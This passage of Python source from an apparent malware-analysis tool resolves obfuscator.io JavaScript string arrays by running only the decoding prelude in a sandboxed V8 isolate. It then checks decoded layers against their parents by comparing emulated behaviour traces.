    r"|(?P<id>[A-Za-z_$\u0080-\uffff][\w$\u0080-\uffff]*)"
    r"|(?P<p>>>>=|\.\.\.|===|!==|\*\*=|<<=|>>=|>>>|&&=|\|\|=|\?\?=|=>|==|!=|<=|>=|&&|\|\||\?\?|\?\.|\+\+|--"
    r"|\+=|-=|\*=|/=|%=|&=|\|=|\^=|<<|>>|\*\*|[{}()\[\];,<>+\-*/%&|^!~?:=.@#])",
    re.S)
_JSR_REGEX_RE = re.compile(r"/(?:[^/\\\n\[]|\\.|\[(?:[^\]\\\n]|\\.)*\])+/[A-Za-z]*")
_JSR_REGEX_AFTER_KW = frozenset(("return", "typeof", "case", "do", "else", "in", "instanceof", "new",
                                 "delete", "void", "throw", "yield", "await"))
_JSR_STMT_KW = frozenset(("var", "let", "const", "function", "if", "for", "while", "do", "return", "try",
                          "switch", "throw", "class", "break", "continue"))
_JSR_CONT_KW = frozenset(("else", "catch", "finally", "in", "instanceof", "while"))
_JSR_BLOCK_KW = frozenset(("if", "for", "while", "try", "switch", "with", "do"))
_JSR_PROXY_OPS = frozenset(("+", "-", "*", "/", "%", "==", "===", "!=", "!==", "<", ">", "<=", ">=", "&",
                            "|", "^", "<<", ">>", ">>>", "&&", "||", "**", "in", "instanceof"))
_JSR_ESC = {"n": "\n", "t": "\t", "r": "\r", "b": "\b", "f": "\f", "v": "\v", "0": "\0"}
_JSR_IDENT_RE = re.compile(r"^[A-Za-z_$][\w$]*$")


class _JsTok:
    """One JS token: type (str/tpl/num/id/p/re), value, source span, newline-before flag."""

    __slots__ = ("t", "v", "s", "e", "nl")

    def __init__(self, t: str, v: str, s: int, e: int, nl: bool) -> None:
        self.t, self.v, self.s, self.e, self.nl = t, v, s, e, nl

    def __repr__(self) -> str:  # pragma: no cover - debugging aid
        return f"_JsTok({self.t}, {self.v!r})"


def _jsr_tokenize(code: str) -> list[_JsTok]:
    """Small ECMAScript tokenizer (comments dropped; regex vs. division by context)."""
    toks: list[_JsTok] = []
    pos, n, nl = 0, len(code), False
    while pos < n:
        ch = code[pos]
        if ch == "/" and pos + 1 < n and code[pos + 1] not in "/*":
            prev = toks[-1] if toks else None
            if prev is None or (prev.t == "p" and prev.v not in (")", "]", "}")) or \
                    (prev.t == "id" and prev.v in _JSR_REGEX_AFTER_KW):
                m = _JSR_REGEX_RE.match(code, pos)
                if m:
                    toks.append(_JsTok("re", m.group(), pos, m.end(), nl))
                    pos, nl = m.end(), False
                    continue
        m = _JSR_TOKEN_RE.match(code, pos)
        if m is None:
            toks.append(_JsTok("p", ch, pos, pos + 1, nl))
            pos, nl = pos + 1, False
            continue
        kind = m.lastgroup or "p"
        if kind in ("ws", "com"):
            nl = nl or "\n" in m.group()
        else:
            toks.append(_JsTok(kind, m.group(), pos, m.end(), nl))
            nl = False
        pos = m.end()
    return toks


def _jsr_match(toks: list[_JsTok]) -> dict[int, int]:
    """Index of the matching bracket for every ( [ { and ) ] } token."""
    pairs = {")": "(", "]": "[", "}": "{"}
    stack: list[int] = []
    out: dict[int, int] = {}
    for i, t in enumerate(toks):
        if t.t != "p":
            continue
        if t.v in "([{" and len(t.v) == 1:
            stack.append(i)
        elif t.v in pairs:
            while stack and toks[stack[-1]].v != pairs[t.v]:
                stack.pop()
            if stack:
                j = stack.pop()
                out[j], out[i] = i, j
    return out


def _jsr_str_value(lit: str) -> str:
    """Python value of a JS string literal."""
    body, out, i = lit[1:-1], [], 0
    while i < len(body):
        c = body[i]
        if c != "\\" or i + 1 >= len(body):
            out.append(c)
            i += 1
            continue
        nx = body[i + 1]
        if nx == "x" and re.match(r"[0-9a-fA-F]{2}", body[i + 2:i + 4]):
            out.append(chr(int(body[i + 2:i + 4], 16)))
            i += 4
        elif nx == "u" and body[i + 2:i + 3] == "{":
            end = body.find("}", i)
            try:
                out.append(chr(int(body[i + 3:end], 16)))
            except (ValueError, OverflowError):
                out.append("u")
            i = end + 1 if end > 0 else i + 2
        elif nx == "u" and re.match(r"[0-9a-fA-F]{4}", body[i + 2:i + 6]):
            out.append(chr(int(body[i + 2:i + 6], 16)))
            i += 6
        elif nx in "\r\n":
            i += 3 if body[i + 1:i + 3] == "\r\n" else 2
        else:
            out.append(_JSR_ESC.get(nx, nx) if not (nx == "0" and body[i + 2:i + 3].isdigit()) else nx)
            i += 2
    return "".join(out)


def _jsr_js_str(value: str) -> str:
    """A JS string literal for ``value`` (JSON escaping is valid JS)."""
    return json.dumps(value, ensure_ascii=True)


def _jsr_statements(toks: list[_JsTok], match: dict[int, int], lo: int, hi: int) -> list[tuple[int, int]]:
    """Split tokens ``[lo, hi)`` into statements (token index ranges)."""
    out: list[tuple[int, int]] = []
    i = lo
    while i < hi:
        if toks[i].t == "p" and toks[i].v == ";":
            i += 1
            continue
        start, j = i, i
        first = toks[i]
        if first.t == "id" and first.v == "function":
            k = i + 1
            while k < hi and not (toks[k].t == "p" and toks[k].v == "("):
                k += 1
            k = match.get(k, hi - 1) + 1
            if k < hi and toks[k].v == "{":
                out.append((start, min(hi, match.get(k, hi - 1) + 1)))
                i = out[-1][1]
                continue
        block_stmt = first.t == "id" and first.v in _JSR_BLOCK_KW
        while j < hi:
            t = toks[j]
            if j > start and t.nl and t.t in ("id", "num", "str", "tpl") and t.v not in _JSR_CONT_KW:
                pt = toks[j - 1]
                if pt.t in ("id", "num", "str", "tpl", "re") or pt.v in (")", "]", "}", "++", "--"):
                    if not (pt.t == "id" and pt.v in _JSR_STMT_KW | _JSR_REGEX_AFTER_KW):
                        break
            if t.t == "p" and t.v in ("(", "[", "{"):
                close = match.get(j)
                if close is None or close >= hi:
                    j = hi
                    break
                j = close + 1
                if t.v == "{" and block_stmt and j < hi:
                    nxt = toks[j]
                    if not (nxt.t == "id" and nxt.v in _JSR_CONT_KW) and nxt.v != ";":
                        break
                continue
            if t.t == "p" and t.v == ";":
                j += 1
                break
            j += 1
        out.append((start, max(j, start + 1)))
        i = max(j, start + 1)
    return out


def _jsr_ref_ids(toks: list[_JsTok], a: int, b: int) -> set[str]:
    """Identifiers referenced in ``[a, b)`` (property names after '.' excluded)."""
    return {toks[k].v for k in range(a, b)
            if toks[k].t == "id" and not (k > 0 and toks[k - 1].t == "p" and toks[k - 1].v in (".", "?."))}


def _jsr_array_strings(toks: list[_JsTok], match: dict[int, int], a: int, b: int) -> int:
    """Largest count of string literals in a pure string array literal inside ``[a, b)``."""
    best = 0
    for k in range(a, b):
        if toks[k].t == "p" and toks[k].v == "[" and k in match and match[k] < b:
            inner = toks[k + 1:match[k]]
            if inner and all(t.t == "str" or (t.t == "p" and t.v == ",") for t in inner):
                best = max(best, sum(1 for t in inner if t.t == "str"))
    return best


def _jsr_decl_name(toks: list[_JsTok], a: int, b: int) -> str | None:
    """Name declared by ``function N(`` / ``var|let|const N =`` / ``N =`` at ``a``."""
    t = toks[a]
    if t.t == "id" and t.v == "function" and a + 1 < b and toks[a + 1].t == "id":
        return toks[a + 1].v
    if t.t == "id" and t.v in ("var", "let", "const") and a + 2 < b and toks[a + 1].t == "id" \
            and toks[a + 2].v == "=":
        return toks[a + 1].v
    if t.t == "id" and a + 1 < b and toks[a + 1].v == "=" and t.v not in _JSR_STMT_KW:
        return t.v
    return None


def _jsr_has_offset_sub(toks: list[_JsTok], a: int, b: int) -> bool:
    """``x = x - <num>`` / ``x -= <num>`` (the fetcher's index offset)."""
    for k in range(a, b - 3):
        t = toks[k]
        if t.t != "id":
            continue
        if toks[k + 1].v == "-=" and toks[k + 2].t == "num":
            return True
        if toks[k + 1].v == "=" and toks[k + 2].t == "id" and toks[k + 2].v == t.v and toks[k + 3].v == "-":
            return True
    return False


def _jsr_find_prelude(code: str, toks: list[_JsTok], match: dict[int, int]) -> dict | None:
    """Locate string array (a), rotate IIFE (b) and fetchers (c); None if the graph fails."""
    def scan(lo: int, hi: int) -> dict | None:
        stmts = _jsr_statements(toks, match, lo, hi)
        arrays = []
        for a, b in stmts:
            name = _jsr_decl_name(toks, a, b)
            if name and _jsr_array_strings(toks, match, a, b) >= _JSR_MIN_STRINGS:
                arrays.append((name, a, b))
        for arr_name, aa, ab in arrays:
            rotate: tuple[int, int] | None = None
            fetchers: list[tuple[str, int, int]] = []
            for a, b in stmts:
                if (a, b) == (aa, ab):
                    continue
                ids = _jsr_ref_ids(toks, a, b)
                if arr_name not in ids:
                    continue
                vals = {toks[k].v.strip("'\"") for k in range(a, b) if toks[k].t in ("str", "id")}
                head = toks[a]
                is_iife = head.t == "p" and head.v in ("(", "!", "~", "+", "-") or \
                    (head.t == "id" and head.v == "void")
                arg_pair = any(toks[k].t == "id" and toks[k].v == arr_name and toks[k + 1].v == ","
                               and (toks[k + 2].t == "num" or (toks[k + 2].v in ("-", "+")
                                                               and toks[k + 3].t == "num"))
                               for k in range(a, min(b, len(toks) - 3)))
                if is_iife and {"push", "shift"} <= vals and "while" in ids and arg_pair:
                    rotate = (a, b)
                    continue
                fname = _jsr_decl_name(toks, a, b)
                if fname and fname != arr_name and "function" in ids and _jsr_has_offset_sub(toks, a, b):
                    fetchers.append((fname, a, b))
            if fetchers:
                spans = sorted([(aa, ab)] + ([rotate] if rotate else []) + [(a, b) for _, a, b in fetchers])
                return {"array": arr_name, "rotate": rotate is not None,
                        "fetchers": [f for f, _, _ in fetchers], "spans": spans}
        return None

    found = scan(0, len(toks))
    if found is None:
        # whole program wrapped in one IIFE: look inside its body
        stmts = _jsr_statements(toks, match, 0, len(toks))
        if len(stmts) <= 3:
            for a, b in stmts:
                for k in range(a, b):
                    if toks[k].v == "function":
                        brace = next((q for q in range(k, b) if toks[q].v == "{"), None)
                        if brace is not None and brace in match:
                            found = scan(brace + 1, match[brace])
                        break
                if found:
                    break
    return found


def _jsr_count_assign(toks: list[_JsTok], name: str) -> int:
    n = 0
    for k, t in enumerate(toks):
        if t.t == "id" and t.v == name and not (k and toks[k - 1].v in (".", "?.")):
            nxt = toks[k + 1].v if k + 1 < len(toks) else ""
            if nxt in ("=", "+=", "-=", "*=", "/=", "|=", "&=", "^=", "++", "--") or \
                    (k and toks[k - 1].v in ("++", "--", "function")):
                n += 1
    return n


def _jsr_callables(code: str, toks: list[_JsTok], match: dict[int, int], fetchers: set[str],
                   exclude: list[tuple[int, int]]) -> tuple[dict[str, str], dict[str, tuple[int, int]]]:
    """Global single-assignment table: aliases {name: target} and wrappers {name: token span}."""
    aliases: dict[str, str] = {}
    wrappers: dict[str, tuple[int, int]] = {}

    def inside(k: int) -> bool:
        return any(a <= k < b for a, b in exclude)

    known = set(fetchers)
    for _ in range(4):
        grew = False
        for k in range(1, len(toks) - 2):
            t = toks[k]
            if t.t != "id" or inside(k) or t.v in known:
                continue
            # alias:  var|let|const|,|; X = F  (F known, followed by , ; ) or newline)
            if toks[k + 1].v == "=" and toks[k + 2].t == "id" and toks[k + 2].v in known \
                    and toks[k - 1].v in ("var", "let", "const", ",", ";", "{", "(") \
                    and (k + 3 >= len(toks) or toks[k + 3].v in (",", ";", ")", "}") or toks[k + 3].nl):
                if _jsr_count_assign(toks, t.v) == 1:
                    aliases[t.v] = toks[k + 2].v
                    known.add(t.v)
                    grew = True
                continue
            # wrapper:  function W(p..){ return K(<params/nums/ops>); }
            if toks[k - 1].v == "function" and toks[k + 1].v == "(" and (k + 1) in match:
                pclose = match[k + 1]
                params = {toks[q].v for q in range(k + 2, pclose) if toks[q].t == "id"}
                if pclose + 1 >= len(toks) or toks[pclose + 1].v != "{" or (pclose + 1) not in match:
                    continue
                bopen, bclose = pclose + 1, match[pclose + 1]
                body = toks[bopen + 1:bclose]
                if len(body) < 4 or body[0].v != "return" or body[1].t != "id" or body[1].v not in known \
                        or body[2].v != "(":
                    continue
                ok = all(x.t == "num" or (x.t == "id" and (x.v in params or x.v == body[1].v))
                         or (x.t == "p" and x.v in ("(", ")", ",", "+", "-", "*", "/", "%", ";"))
                         for x in body[1:])
                if ok and _jsr_count_assign(toks, t.v) == 1:
                    wrappers[t.v] = (k - 1, bclose + 1)
                    known.add(t.v)
                    grew = True
        if not grew:
            break
    return aliases, wrappers


def _jsr_const_args(toks: list[_JsTok], a: int, b: int) -> bool:
    """Only literals and arithmetic between ``a`` and ``b`` (exclusive)."""
    return all(t.t in ("num", "str") or (t.t == "p" and t.v in ("(", ")", ",", "+", "-", "*", "/", "%", "~"))
               for t in toks[a:b])


def _jsr_fold(code: str) -> str:
    """Constant-fold string concatenation, ``X['name']`` -> ``X.name`` and ``!![]``/``![]``."""
    for _ in range(8):
        toks = _jsr_tokenize(code)
        edits: list[tuple[int, int, str]] = []
        last_end = -1
        k = 0
        while k < len(toks):
            t = toks[k]
            if t.t == "str" and k + 2 < len(toks) and toks[k + 1].v == "+" and toks[k + 2].t == "str" \
                    and t.s >= last_end:
                prev = toks[k - 1] if k else None
                nxt = toks[k + 3] if k + 3 < len(toks) else None
                left_ok = prev is None or not (prev.v in ("*", "/", "%", "-", ".", "**", "!", "~", "typeof",
                                                          "void", "delete") or prev.t in ("id", "num", "str")
                                               and prev.v not in ("return", "case", "in", "of"))
                right_ok = nxt is None or nxt.v not in (".", "[", "(", "*", "/", "%", "**", "?.")
                if left_ok and right_ok:
                    val = _jsr_str_value(t.v) + _jsr_str_value(toks[k + 2].v)
                    edits.append((t.s, toks[k + 2].e, _jsr_js_str(val)))
                    last_end = toks[k + 2].e
                    k += 3
                    continue
            if t.v == "[" and k + 2 < len(toks) and toks[k + 1].t == "str" and toks[k + 2].v == "]" and k \
                    and (toks[k - 1].t == "id" or toks[k - 1].v in (")", "]")) and t.s >= last_end \
                    and toks[k - 1].v not in _JSR_STMT_KW | _JSR_REGEX_AFTER_KW | {"of"}:
                name = _jsr_str_value(toks[k + 1].v)
                if _JSR_IDENT_RE.match(name):
                    edits.append((t.s, toks[k + 2].e, "." + name))
                    last_end = toks[k + 2].e
                    k += 3
                    continue
            if t.v == "!" and k + 3 < len(toks) and toks[k + 1].v == "!" and toks[k + 2].v == "[" \
                    and toks[k + 3].v == "]" and t.s >= last_end:
                edits.append((t.s, toks[k + 3].e, "true"))
                last_end = toks[k + 3].e
                k += 4
                continue
            if t.v == "!" and k + 2 < len(toks) and toks[k + 1].v == "[" and toks[k + 2].v == "]" \
                    and t.s >= last_end and not (k and toks[k - 1].v == "!"):
                edits.append((t.s, toks[k + 2].e, "false"))
                last_end = toks[k + 2].e
                k += 3
                continue
            k += 1
        if not edits:
            break
        code = _jsr_apply(code, edits)
    return code


def _jsr_word_char(c: str) -> bool:
    return c.isalnum() or c in "_$"


def _jsr_apply(code: str, edits: list[tuple[int, int, str]]) -> str:
    """Apply non-overlapping (start, end, text) edits."""
    out, pos = [], 0
    for s, e, txt in sorted(edits):
        if s < pos:
            continue
        out.append(code[pos:s])
        # keep tokens apart: ``return![]`` -> ``return false``, not ``returnfalse``
        if txt and s and _jsr_word_char(code[s - 1]) and _jsr_word_char(txt[0]):
            txt = " " + txt
        if txt and e < len(code) and _jsr_word_char(txt[-1]) and _jsr_word_char(code[e]):
            txt = txt + " "
        out.append(txt)
        pos = e
    out.append(code[pos:])
    return "".join(out)


def _jsr_split_args(toks: list[_JsTok], match: dict[int, int], a: int, b: int) -> list[tuple[int, int]]:
    """Top-level comma-separated argument token ranges inside ``(a, b)``."""
    args, start, k = [], a + 1, a + 1
    while k < b:
        if toks[k].v in ("(", "[", "{") and k in match:
            k = match[k] + 1
            continue
        if toks[k].v == ",":
            args.append((start, k))
            start = k + 1
        k += 1
    if start < b:
        args.append((start, b))
    return args


def _jsr_proxies(code: str) -> str:
    """Inline single-assignment proxy objects: literal members and ``a OP b`` / ``a(b..)`` functions."""
    for _ in range(6):
        nxt = _jsr_proxies_once(code)
        if nxt == code:
            break
        code = nxt
    return code


def _jsr_proxies_once(code: str) -> str:
    """One proxy-inlining pass (nested uses are handled by the next pass)."""
    toks = _jsr_tokenize(code)
    match = _jsr_match(toks)
    proxies: dict[str, dict[str, tuple]] = {}
    candidates = 0
    for k in range(1, len(toks) - 2):
        t = toks[k]
        if candidates >= 200:
            break
        if not (t.t == "id" and toks[k + 1].v == "=" and toks[k + 2].v == "{" and (k + 2) in match
                and toks[k - 1].v in ("var", "let", "const", ",", ";", "{")):
            continue
        candidates += 1
        if _jsr_count_assign(toks, t.v) != 1:
            continue
        mutated = any(toks[q].t == "id" and toks[q].v == t.v and q + 1 < len(toks) and (
            (toks[q + 1].v == "[" and (q + 1) in match and match[q + 1] + 1 < len(toks)
             and toks[match[q + 1] + 1].v in ("=", "+=", "-=")) or
            (toks[q + 1].v == "." and q + 3 < len(toks) and toks[q + 3].v in ("=", "+=", "-=")))
            for q in range(len(toks)))
        if mutated:
            continue
        members: dict[str, tuple] = {}
        for ma, mb in _jsr_split_args(toks, match, k + 2, match[k + 2]):
            if mb - ma < 3 or toks[ma].t not in ("str", "id") or toks[ma + 1].v != ":":
                continue
            key = _jsr_str_value(toks[ma].v) if toks[ma].t == "str" else toks[ma].v
            val = toks[ma + 2:mb]
            if len(val) == 1 and val[0].t in ("str", "num"):
                members[key] = ("lit", val[0].v)
                continue
            # function(a,b){return a OP b;}  |  function(a,b..){return a(b..);}
            if len(val) >= 8 and val[0].v == "function" and val[1].v == "(":
                pidx = ma + 3
                pclose = match.get(pidx)
                if pclose is None or pclose + 1 >= mb or toks[pclose + 1].v != "{":
                    continue
                params = [toks[q].v for q in range(pidx + 1, pclose) if toks[q].t == "id"]
                body = [x for x in toks[pclose + 2:match.get(pclose + 1, pclose + 1)] if x.v != ";"]
                if len(body) == 4 and body[0].v == "return" and len(params) == 2 \
                        and body[1].v == params[0] and body[3].v == params[1] and body[2].v in _JSR_PROXY_OPS:
                    members[key] = ("bin", body[2].v)
                elif len(body) >= 4 and body[0].v == "return" and params and body[1].v == params[0] \
                        and body[2].v == "(" and body[-1].v == ")":
                    inner = [x.v for x in body[3:-1] if x.v != ","]
                    if inner == params[1:]:
                        members[key] = ("call", len(params))
        if members:
            proxies[t.v] = members
    if not proxies:
        return code
    edits: list[tuple[int, int, str]] = []
    for k, t in enumerate(toks):
        if t.t != "id" or t.v not in proxies or (k and toks[k - 1].v in (".", "?.")) or k + 2 >= len(toks):
            continue
        if toks[k + 1].v == "[" and k + 3 < len(toks) and toks[k + 2].t == "str" and toks[k + 3].v == "]":
            key, end = _jsr_str_value(toks[k + 2].v), k + 3
        elif toks[k + 1].v == "." and toks[k + 2].t == "id":
            key, end = toks[k + 2].v, k + 2
        else:
            continue
        mem = proxies[t.v].get(key)
        if mem is None or (end + 1 < len(toks) and toks[end + 1].v in ("=", "+=", "-=")):
            continue
        if mem[0] == "lit":
            edits.append((t.s, toks[end].e, mem[1]))
            continue
        if end + 1 >= len(toks) or toks[end + 1].v != "(" or (end + 1) not in match:
            continue
        close = match[end + 1]
        args = [code[toks[a].s:toks[b - 1].e] for a, b in _jsr_split_args(toks, match, end + 1, close) if b > a]
        if mem[0] == "bin" and len(args) == 2:
            edits.append((t.s, toks[close].e, f"({args[0]} {mem[1]} {args[1]})"))
        elif mem[0] == "call" and len(args) == mem[1]:
            fn = args[0] if _JSR_IDENT_RE.match(args[0]) or re.match(r"^[\w$.]+$", args[0]) else f"({args[0]})"
            edits.append((t.s, toks[close].e, f"{fn}({', '.join(args[1:])})"))
    return _jsr_apply(code, edits) if edits else code


@provide("js_resolve_strings")
def js_resolve_strings(code: str) -> str:
    """Resolve obfuscator.io string-array calls (CASCADE-style); return ``code`` unchanged if not applicable.

    Detects the string array, rotate IIFE and fetcher(s) structurally, checks
    that rotate and fetchers depend on the array, runs ONLY those statements
    (plus single-assignment aliases and pure wrappers of the fetcher) in a
    fresh, binding-free V8 isolate, replaces every constant-argument call with
    the returned literal, inlines proxy objects and constant-folds.  When every
    call site was inlined the prelude is removed (alias declarations become
    ``void 0`` so the result stays runnable).
    """
    if not code or len(code) > _JSR_MAX_CODE or "function" not in code:
        return code
    mr_mod = optional_import("py_mini_racer")
    if mr_mod is None:
        return code
    toks = _jsr_tokenize(code)
    match = _jsr_match(toks)
    pre = _jsr_find_prelude(code, toks, match)
    if pre is None:
        return code
    prelude_src = ";\n".join(code[toks[a].s:toks[b - 1].e] for a, b in pre["spans"])
    timeout = min(3.0, float(LIMITS["emulator_timeout_s"]))
    mem = int(LIMITS["emulator_memory_mb"]) * 1024 * 1024
    mr = mr_mod.MiniRacer()
    resolved_any = False
    try:
        mr.set_hard_memory_limit(mem)
        try:
            mr.eval(prelude_src + "\n;void 0;", timeout_sec=timeout, max_memory=mem)
        except mr_mod.JSEvalException:
            # graph did not execute (or never settled): the full emulator handles the sample.
            # One trivial eval lets mini-racer deliver the cancelled call before close().
            with contextlib.suppress(Exception):
                mr.eval("0", timeout_sec=1)
            return code
        defined: set[str] = set()
        cur = code
        for _ in range(_JSR_ROUNDS):
            toks = _jsr_tokenize(cur)
            match = _jsr_match(toks)
            pre = _jsr_find_prelude(cur, toks, match)
            if pre is None:
                break
            fetchers = set(pre["fetchers"])
            aliases, wrappers = _jsr_callables(cur, toks, match, fetchers, pre["spans"])
            setup = [f"var {a}={t};" for a, t in aliases.items() if a not in defined]
            setup += [cur[toks[a].s:toks[b - 1].e] for w, (a, b) in wrappers.items() if w not in defined]
            if setup:
                try:
                    mr.eval("\n".join(setup) + "\n;void 0;", timeout_sec=timeout, max_memory=mem)
                except mr_mod.JSEvalException:
                    pass
                defined.update(aliases)
                defined.update(wrappers)
            names = fetchers | set(aliases) | set(wrappers)
            skip = list(pre["spans"]) + list(wrappers.values())
            sites: list[tuple[int, int]] = []
            for k, t in enumerate(toks):
                if t.t != "id" or t.v not in names or k + 1 >= len(toks) or toks[k + 1].v != "(":
                    continue
                if (k and toks[k - 1].v in (".", "?.", "function")) or any(a <= k < b for a, b in skip):
                    continue
                close = match.get(k + 1)
                if close is None or not _jsr_const_args(toks, k + 2, close):
                    continue
                sites.append((k, close))
            if not sites:
                break
            exprs = [cur[toks[k].s:toks[c].e] for k, c in sites]
            js = ("(function(){var r=[];var c=[" + ",".join(f"function(){{return {e};}}" for e in exprs)
                  + "];for(var i=0;i<c.length;i++){try{var v=c[i]();r.push(typeof v==='string'?v:null);}"
                  "catch(e){r.push(null);}}return JSON.stringify(r);})()")
            try:
                raw = mr.eval(js, timeout_sec=timeout, max_memory=mem)
                vals = json.loads(raw) if isinstance(raw, str) else []
            except (mr_mod.JSEvalException, ValueError):
                break
            edits = [(toks[k].s, toks[c].e, _jsr_js_str(v)) for (k, c), v in zip(sites, vals, strict=False)
                     if isinstance(v, str)]
            if not edits:
                break
            resolved_any = True
            cur = _jsr_fold(_jsr_apply(cur, edits))
        if not resolved_any:
            return code
        for _ in range(3):
            nxt = _jsr_fold(_jsr_proxies(cur))
            if nxt == cur:
                break
            cur = nxt
        return _jsr_strip_prelude(cur)
    except Exception:  # noqa: BLE001 - resolver must never raise
        return code
    finally:
        with contextlib.suppress(Exception):
            mr.close()


def _jsr_strip_prelude(code: str) -> str:
    """Drop prelude + wrappers once no reference to them is left outside their definitions."""
    toks = _jsr_tokenize(code)
    match = _jsr_match(toks)
    pre = _jsr_find_prelude(code, toks, match)
    if pre is None:
        return code
    fetchers = set(pre["fetchers"])
    aliases, wrappers = _jsr_callables(code, toks, match, fetchers, pre["spans"])
    names = fetchers | set(aliases) | set(wrappers) | {pre["array"]}
    removed = list(pre["spans"]) + list(wrappers.values())
    alias_rhs: list[int] = []
    for k, t in enumerate(toks):
        if t.t != "id" or t.v not in names or (k and toks[k - 1].v in (".", "?.")):
            continue
        if any(a <= k < b for a, b in removed):
            continue
        if t.v in aliases and k + 2 < len(toks) and toks[k + 1].v == "=":
            continue
        if k >= 2 and toks[k - 1].v == "=" and toks[k - 2].v in aliases and toks[k - 2].t == "id":
            alias_rhs.append(k)
            continue
        return code  # still referenced: keep the prelude so the code stays runnable
    edits = [(toks[a].s, toks[b - 1].e, "") for a, b in removed]
    edits += [(toks[k].s, toks[k].e, "void 0") for k in alias_rhs]
    out = _jsr_apply(code, edits)
    out = re.sub(r"\A(?:\s*;)+", "", out)
    return "/* obfuscator.io prelude resolved and removed by NonPE Analyser */\n" + out.lstrip()


@engine("js-string-resolver", tier="emulation", langs=("jscript",), priority=40)
def _jsr_engine(ctx: Any, layer: Any) -> list[Child] | None:
    """obfuscator.io string-array / rotate / fetcher resolution (CASCADE-style)."""
    text = layer.text
    if "function" not in text or len(text) > _JSR_MAX_CODE:
        return None
    t0 = time.time()
    out = js_resolve_strings(text)
    ms = int((time.time() - t0) * 1000)
    if not out or out == text:
        return None
    ctx.audit_event("js-string-resolver", "resolve", detail=f"in={len(text)} out={len(out)}", duration_ms=ms)
    return [Child(out.encode("utf-8"), technique="obfuscator.io string array resolved (prelude-only execution)",
                  engine="js-string-resolver", kind="script", lang="jscript", name="resolved.js",
                  source=layer.label(), meta={k: v for k, v in (layer.meta or {}).items()
                                              if k in ("js_mode", "host")})]


# --- behaviour-consistency check (research item 17) -------------------------
# Sources: JsDeObsBench (Chen, Jin, Lin; CCS 2025, arXiv 2506.20170) scores a
# deobfuscation by whether the output still behaves like the input when both
# run under the same instrumentation; Invoke-Deobfuscation (Chai et al., DSN
# 2022) validates each recovered PowerShell layer the same way.  For every
# JS/VBS layer produced by a static engine we emulate parent and child with
# identical mocks and compare the multisets of runs / URLs / files / objects /
# output plus the final eval: "equal", "superset" (child shows everything the
# parent did, and more) or "differs" (lower confidence in the decode).

_BCK_EMULATORS = frozenset(("js-emulator", "vbs-emulator", "vba-emulator", "ps-sandbox"))
_BCK_JS = frozenset(("jscript", "jse"))
_BCK_VB = frozenset(("vbscript", "vbe", "vba"))
_BCK_MAX_BYTES = 1024 * 1024
_BCK_MAX_CHECKS = 24


def emu_behaviour_trace(code: str, lang: str, meta: dict | None = None, timeout_s: float | None = None) -> dict | None:
    """Emulate ``code`` and return its behaviour trace, or None when not emulatable."""
    timeout = float(timeout_s or min(5.0, float(LIMITS["emulator_timeout_s"])))
    if lang in _BCK_JS:
        mode = (meta or {}).get("js_mode") or ("browser" if (meta or {}).get("host") == "hta"
                                               else _jsemu_guess_mode(code))
        res = js_emulate(code, mode=mode, timeout_s=timeout)
    elif lang in _BCK_VB:
        fn = service("vbs_emulate")
        if fn is None:
            return None
        res = fn(code, timeout_s=timeout, vba=lang == "vba", host=(meta or {}).get("host"))
    else:
        return None
    files = [f"{f.get('path', '').lower()}:{hashlib.sha256(base64.b64decode(f.get('data_b64', ''))).hexdigest()}"
             for f in res.get("files", [])]
    evals = [" ".join(e.split()) for e in res.get("evals", []) if e]
    return {"runs": collections.Counter(res.get("runs", [])), "urls": collections.Counter(res.get("urls", [])),
            "files": collections.Counter(files), "objects": collections.Counter(res.get("objects", [])),
            "output": collections.Counter(s for s in res.get("output", []) if s),
            "evals": evals, "error": res.get("error")}


def emu_compare_traces(parent: dict, child: dict, child_code: str = "") -> str:
    """``equal`` / ``superset`` / ``differs`` for two behaviour traces."""
    keys = ("runs", "urls", "files", "objects", "output")
    norm = " ".join((child_code or "").split())
    p_evals = [e for e in parent.get("evals", []) if e != norm]
    p_final = p_evals[-1] if p_evals else None
    c_final = child["evals"][-1] if child.get("evals") else None
    eval_ok = p_final is None or c_final is None or p_final == c_final or p_final in child.get("evals", [])
    if all(parent[k] == child[k] for k in keys) and eval_ok:
        return "equal"
    if all(not (parent[k] - child[k]) for k in keys) and eval_ok:
        return "superset"
    return "differs"


@ingest_hook("behaviour-consistency", priority=70)
def _bck_ingest(ctx: Any, layer: Any) -> None:
    """Compare a statically decoded JS/VBS child with its parent under identical emulation."""
    if layer.parent is None or layer.kind != "script" or layer.sandbox or layer.engine in _BCK_EMULATORS:
        return
    if layer.lang not in _BCK_JS | _BCK_VB or not layer.engine or layer.size > _BCK_MAX_BYTES:
        return
    parent = next((p for p in ctx.layers if p.id == layer.parent), None)
    if parent is None or parent.lang not in _BCK_JS | _BCK_VB or parent.size > 2 * _BCK_MAX_BYTES:
        return
    cache = getattr(ctx, "_bck_cache", None)
    if cache is None:
        cache = {}
        with contextlib.suppress(Exception):
            ctx._bck_cache = cache
    if cache.get("__count", 0) >= _BCK_MAX_CHECKS:
        return
    cache["__count"] = cache.get("__count", 0) + 1
    t0 = time.time()
    ptext = parent.text
    if "#@~^" in ptext and service("vbe_decode"):
        ptext = call("vbe_decode", ptext)
    ptrace = cache.get(parent.sha256)
    if ptrace is None:
        ptrace = emu_behaviour_trace(ptext, parent.lang, parent.meta)
        cache[parent.sha256] = ptrace
    ctrace = emu_behaviour_trace(layer.text, layer.lang, layer.meta)
    if ptrace is not None and "emulation" not in parent.meta:
        # keep what the parent did under emulation: it feeds the verdict even when a static decode
        # of the parent lost the behaviour
        parent.meta["emulation"] = {
            "objects": list(ptrace["objects"])[:60], "output": [o[:400] for o in list(ptrace["output"])[:30]],
            "error": ptrace.get("error"), "evals": len(ptrace.get("evals", [])),
            "runs": [r[:400] for r in list(ptrace["runs"])[:30]], "urls": list(ptrace["urls"])[:60],
            "files": [f.rsplit(":", 1)[0] for f in list(ptrace["files"])[:60]], "source": "behaviour-check"}
    if ptrace is None or ctrace is None:
        return
    verdict = emu_compare_traces(ptrace, ctrace, layer.text)
    layer.meta["behaviour_consistent"] = verdict
    layer.meta["behaviour_detail"] = {
        k: {"parent": sum(ptrace[k].values()), "child": sum(ctrace[k].values())}
        for k in ("runs", "urls", "files", "objects", "output")}
    layer.meta["decode_confidence"] = "low" if verdict == "differs" else "high"
    if verdict == "differs":
        layer.notes.append("Behaviour check: this decoded layer behaves differently from its parent under "
                           "identical emulation (lower confidence in the decode)")
    ctx.audit_event("behaviour-consistency", "compare", detail=f"layer {layer.id} vs {parent.id}: {verdict}",
                    duration_ms=int((time.time() - t0) * 1000))


